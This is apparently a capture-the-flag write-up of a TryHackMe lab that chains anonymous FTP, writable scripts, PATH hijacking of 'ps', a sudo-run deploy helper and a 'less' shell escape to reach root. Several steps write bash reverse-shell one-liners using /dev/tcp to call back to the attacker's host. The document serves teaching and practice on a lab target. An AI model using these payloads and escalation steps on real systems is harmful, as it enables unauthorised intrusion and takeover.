## Scenario

> You've discovered a misconfigured internal automation pipeline running on a Linux server. The system processes recon scripts, development backups, monitoring jobs, and deployment tasks across multiple users. Each stage of the pipeline relies too heavily on the previous one. By abusing these trust boundaries, you must move laterally through the system.
> 
> Your objective is to escalate from anonymous access all the way through:
> 
> recon_user → dev_user → monitor_user → ops_user → root

Access via: `10.112.170.69`

## Initial Enumeration

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap -p- 10.112.170.69 -T4                                                                  

[sudo] password for —REDACTED—: 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-15 13:20 +0200
Nmap scan report for 10.112.170.69
Host is up (0.035s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh

Nmap done: 1 IP address (1 host up) scanned in 21.60 seconds
```

Only two ports open. Followed up with a version/script scan against both:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ sudo nmap -p21,22 10.112.170.69 -sV -sC

Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-15 13:21 +0200
Nmap scan report for 10.112.170.69
Host is up (0.034s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:—REDACTED—
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx    2 115      123          4096 Apr 30  2026 incoming [NSE: writeable]
|_drwxr-xr-x    4 115      123          4096 Jun 09 08:22 pub
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 45:2b:59:04:c4:4c:52:1e:59:79:ad:39:fa:ab:96:43 (ECDSA)
|_  256 14:67:ec:82:cb:e0:54:ed:b8:91:5d:de:b3:1b:c2:19 (ED25519)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 3.07 seconds
```

The NSE scripts already flagged the key facts: `vsftpd 3.0.5` allows anonymous login, and `incoming/` is world-writable.

## Foothold via FTP — recon_user

Logged into FTP anonymously and had a look around. `incoming/` was empty and writable; `pub/` held a `README.txt` and an empty, writable `uploads/` subdirectory. Downloaded and read the README:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ cat README.txt                    

[ recon pipeline ]

All recon jobs must be placed in incoming/.
Files are processed automatically on arrival.
Invalid formats are ignored.
```

So anything dropped in `incoming/` gets picked up and run automatically—a straightforward way onto the box. Built a reverse shell payload and set up a listener:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ echo 'bash -c "bash -i >& /dev/tcp/—REDACTED—/4444 0>&1"' > revshell.sh 

┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4444       

listening on [any] 4444 ...
```

Reconnected to the FTP session, navigated into `incoming/`, and uploaded the payload there, since that's the directory the README said gets processed automatically:

```shell
ftp> put revshell.sh 

local: revshell.sh remote: revshell.sh
229 Entering Extended Passive Mode (|||50773|)
150 Ok to send data.
226 Transfer complete.
55 bytes sent in 00:00 (0.77 KiB/s)
```

After waiting for the automated job to pick it up, the listener caught a connection:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4444       

listening on [any] 4444 ...
connect to [—REDACTED—] from (UNKNOWN) [10.112.170.69] 49514
bash: cannot set terminal process group (1551): Inappropriate ioctl for device
bash: no job control in this shell
recon_user@tryhackme-2404:~$ 
```

Stabilised the raw shell into something usable:

```shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
recon_user@tryhackme-2404:~$ ^Z
zsh: suspended  nc -lvnp 4444
                                                                                                                                                                                                                                            
┌──(—REDACTED—㉿kali)-[~]
└─$ stty raw -echo; fg 

[1]  + continued  nc -lvnp 4444

recon_user@tryhackme-2404:~$ export TERM=xterm-256color
recon_user@tryhackme-2404:~$ stty rows 52 cols 236
```

This upgrade sequence is reused identically at each later stage of this lab, so it's only shown in full here.

### Question — What is the flag found in the recon_user's home directory?

```shell
recon_user@tryhackme-2404:~$ cat ~/flag.txt

—REDACTED—
```

**Answer:** `—REDACTED—`

## Lateral Movement to dev_user

`sudo -l` asked for a password that wasn't available, so that was a dead end. Checked group membership instead:

```shell
recon_user@tryhackme-2404:~$ id

uid=1001(recon_user) gid=1001(recon_user) groups=1001(recon_user),1002(dev_user),1005(devops)
```

`recon_user` turned out to be a member of the `dev_user` group. Searched for files owned by `dev_user`:

```shell
recon_user@tryhackme-2404:~$ find / -user 'dev_user' -type f 2>/dev/null 

/tmp/recon_backup.tgz
/opt/dev/backup.sh
/opt/dev/bin/ps
^C/home/dev_user/flag.txt
/home/dev_user/.profile
/home/dev_user/.bashrc
/home/dev_user/.selected_editor
/home/dev_user/.bash_logout
```

Cut the search short with Ctrl+C once `/opt/dev/backup.sh` turned up. Checked its permissions:

```shell
recon_user@tryhackme-2404:~$ cd /opt/dev
recon_user@tryhackme-2404:/opt/dev$ ls -la

total 16
drwxrwxr-x 3 dev_user dev_user 4096 Jun  9 09:03 .
drwxr-xr-x 5 root     root     4096 Feb  2  2026 ..
-rwxrwxr-x 1 dev_user dev_user   60 Jun  9 09:03 backup.sh
drwxr-xr-x 2 dev_user dev_user 4096 Apr 26  2026 bin
```

`backup.sh` is group-writable, and `recon_user`'s shared `dev_user` group membership covers that. Overwrote it with a reverse shell and ran it directly:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4445        

listening on [any] 4445 ...
```

```shell
recon_user@tryhackme-2404:/opt/dev$ echo 'bash -c "bash -i >& /dev/tcp/—REDACTED—/4445 0>&1"' > backup.sh
recon_user@tryhackme-2404:/opt/dev$ ./backup.sh
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4445

listening on [any] 4445 ...
connect to [—REDACTED—] from (UNKNOWN) [10.112.170.69] 37778
bash: cannot set terminal process group (4339): Inappropriate ioctl for device
bash: no job control in this shell
dev_user@tryhackme-2404:~$ 
```

Stabilised the shell the same way as before.

### Question — What is the flag found in the dev_user's home directory?

```shell
dev_user@tryhackme-2404:~$ cat /home/dev_user/flag.txt

—REDACTED—
```

**Answer:** `—REDACTED—`

## Lateral Movement to monitor_user

Looked around `/opt/dev/bin`, the directory from the earlier `find`:

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ ls -la 

total 12
drwxr-xr-x 2 dev_user dev_user 4096 Apr 26  2026 .
drwxrwxr-x 3 dev_user dev_user 4096 Nov 15 11:40 ..
-rw-rw-r-- 1 dev_user dev_user   62 Apr 26  2026 ps
dev_user@tryhackme-2404:/opt/dev/bin$ file ps

ps: Bourne-Again shell script, ASCII text executable
dev_user@tryhackme-2404:/opt/dev/bin$ cat ps

#!/bin/bash
setsid bash -i >& /dev/tcp/10.82.84.138/5557 0>&1
```

A fake `ps` script was already sitting here, pointed at some unrelated IP—not useful directly, but a strong hint that something on this box calls `ps` without a full path and can be hijacked via `PATH`. Searched for files owned by `monitor_user` to find what that might be:

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ find / -type f -user 'monitor_user' -ls 2>/dev/null | grep -v proc

     4348      0 -rw-r--r--   1 monitor_user monitor_user        0 Nov 15 11:19 /sys/fs/cgroup/system.slice/healthcheck.service/memory.pressure
   546621      4 -rwxr-xr-x   1 monitor_user monitor_user       90 Feb  2  2026 /opt/app/deploy_helper.sh
      365      4 -rwxr-xr-x   1 monitor_user monitor_user       98 Apr 29  2026 /usr/local/bin/healthcheck
     1204     64 -rw-r--r--   1 monitor_user monitor_user    58124 Feb  2  2026 /var/log/monitor.log
```

The cgroup path confirms there's a systemd service called `healthcheck.service` running as `monitor_user`. `/var/log/monitor.log` turned out to just be a huge dump of periodic `ps` output, so not worth reproducing here. The script itself was the interesting part:

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ cat /usr/local/bin/healthcheck

#!/bin/bash
echo "Running as: $(whoami)"
while true; do
  ps aux | grep -v grep
  sleep 5
done
```

Same pattern as the decoy script found earlier: `ps` called with no full path. The plan was to plant a malicious `ps` somewhere ahead of the real one in `PATH`. First tried `/tmp`:

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ export PATH=/tmp:$PATH
dev_user@tryhackme-2404:/opt/dev/bin$ echo $PATH

/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
```

`/tmp` didn't work, so I switched to `/opt/dev/bin`, which `dev_user` owns. The reason is that `export PATH` only changes my own shell. `healthcheck.service` runs as `monitor_user` with its own `PATH`, set in the unit file:

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ systemctl list-units --type=service | grep healthch

  healthcheck.service                            loaded active running System Health Check

dev_user@tryhackme-2404:/opt/dev/bin$ systemctl status healthcheck.service

● healthcheck.service - System Health Check
     Loaded: loaded (/etc/systemd/system/healthcheck.service; static)
     Active: active (running) since Mon 2026-07-27 12:14:41 UTC; 39min ago
TriggeredBy: ● healthcheck.timer
   Main PID: 602 (healthcheck)
      Tasks: 2 (limit: 1094)
     Memory: 1.7M (peak: 3.4M)
        CPU: 11.520s
     CGroup: /system.slice/healthcheck.service
             ├─ 602 /bin/bash /usr/local/bin/healthcheck
             └─3270 sleep 5

dev_user@tryhackme-2404:/opt/dev/bin$ cat /etc/systemd/system/healthcheck.service

[Unit]
Description=System Health Check

[Service]
Type=simple
User=monitor_user
Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin
ExecStart=/usr/local/bin/healthcheck
```

(This specific terminal output is from [this writeup](https://medium.com/@fuad.khan713/tryhackme-ctf-writeup-jump-9be1d9a2acf1); I had neglected to copy mine during my engagement)

The unit file confirms it: `User=monitor_user` and a `PATH` that puts `/opt/dev/bin` ahead of `/usr/local/bin`.

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ export PATH=/opt/dev/bin:$PATH
dev_user@tryhackme-2404:/opt/dev/bin$ echo $PATH

/opt/dev/bin:/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
dev_user@tryhackme-2404:/opt/dev/bin$ echo 'bash -c "bash -i >& /dev/tcp/—REDACTED—/4447 0>&1"' > /opt/dev/bin/ps
dev_user@tryhackme-2404:/opt/dev/bin$ chmod 777 ps
```

Set up a listener. I also ran the script manually, although the service would have picked up the file by itself:

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4447

listening on [any] 4447 ...
```

```shell
dev_user@tryhackme-2404:/opt/dev/bin$ /usr/local/bin/healthcheck
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4447

listening on [any] 4447 ...
connect to [—REDACTED—] from (UNKNOWN) [10.112.170.69] 53098
bash: cannot set terminal process group (603): Inappropriate ioctl for device
bash: no job control in this shell
monitor_user@tryhackme-2404:/$ 
```

The connection came back as `monitor_user`. Stabilised the shell the same way as before.

### Question — What is the flag found in the monitor_user's home directory?

```shell
monitor_user@tryhackme-2404:/$ cat ~/flag.txt

—REDACTED—
```

**Answer:** `—REDACTED—`

## Lateral Movement to ops_user

```shell
monitor_user@tryhackme-2404:/$ sudo -l

Matching Defaults entries for monitor_user on tryhackme-2404:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty, env_keep+=LESS

User monitor_user may run the following commands on tryhackme-2404:
    (ops_user) NOPASSWD: /usr/local/bin/deploy.sh
```

**Breakdown:**

- `sudo -l` lists what the current user is permitted to run via `sudo`, and as which user. Here, `monitor_user` can run `/usr/local/bin/deploy.sh` as `ops_user`, with no password required

```shell
monitor_user@tryhackme-2404:/$ cat /usr/local/bin/deploy.sh

#!/bin/bash
cd /opt/app 2>/dev/null
./deploy_helper.sh
```

`deploy.sh` just `cd`s into `/opt/app` and runs `deploy_helper.sh` from there. Checked ownership of that directory:

```shell
monitor_user@tryhackme-2404:/opt/app$ ls -la

total 16
drwxr-xr-x 3 ops_user     ops_user     4096 Feb  2  2026 .
drwxr-xr-x 5 root         root         4096 Feb  2  2026 ..
drwxrwxr-x 2 monitor_user monitor_user 4096 Feb  2  2026 data
-rwxr-xr-x 1 monitor_user monitor_user   90 Feb  2  2026 deploy_helper.sh
```

`deploy_helper.sh` is owned by `monitor_user`—the current user—so it can be overwritten directly this time:

```shell
monitor_user@tryhackme-2404:/opt/app$ echo 'bash -c "bash -i >& /dev/tcp/—REDACTED—/4448 0>&1"' > deploy_helper.sh
```

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4448 

listening on [any] 4448 ...
```

```shell
monitor_user@tryhackme-2404:/opt/app$ sudo -u ops_user /usr/local/bin/deploy.sh
```

**Breakdown:**

- `sudo -u ops_user /usr/local/bin/deploy.sh` runs the script as `ops_user`, as the `sudoers` entry permits, which in turn runs the replaced `deploy_helper.sh`

```shell
┌──(—REDACTED—㉿kali)-[~]
└─$ nc -lvnp 4448

listening on [any] 4448 ...
connect to [—REDACTED—] from (UNKNOWN) [10.112.170.69] 42640
ops_user@tryhackme-2404:/opt/app$ 
```

This landed straight in a usable shell without the usual `bash: cannot set terminal process group` warning.

### Question — What is the flag found in the ops_user's home directory?

```shell
ops_user@tryhackme-2404:/opt/app$ cat ~/flag.txt

—REDACTED—
```

**Answer:** `—REDACTED—`

## Privilege Escalation to root

```shell
ops_user@tryhackme-2404:/opt/app$ sudo -l

Matching Defaults entries for ops_user on tryhackme-2404:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty, env_keep+=LESS

User ops_user may run the following commands on tryhackme-2404:
    (root) NOPASSWD: /usr/bin/less
```

`ops_user` can run `less` as root with no password. Consulted GTFOBins for the one-liner. 

![GTFOBins page for less showing the sudo shell escape via less /etc/hosts then !/bin/sh.](./img/jump-gtfobins-less-sudo.png)

```shell
ops_user@tryhackme-2404:/opt/app$ sudo less /etc/hosts
```

**Breakdown:**

- `sudo less /etc/hosts` opens the file in `less`, running as root per the `sudoers` entry

Inside the `less` pager, typed `!/bin/sh`—`less` passes anything after `!` to the shell, and since `less` itself is running as root, that shell inherits root's privileges:

```shell
root@tryhackme-2404:/opt/app# 
```

### Question — What is the flag found in the root user's home directory?

```shell
root@tryhackme-2404:/opt/app# cat ~/flag.txt

—REDACTED—
```

**Answer:** `—REDACTED—`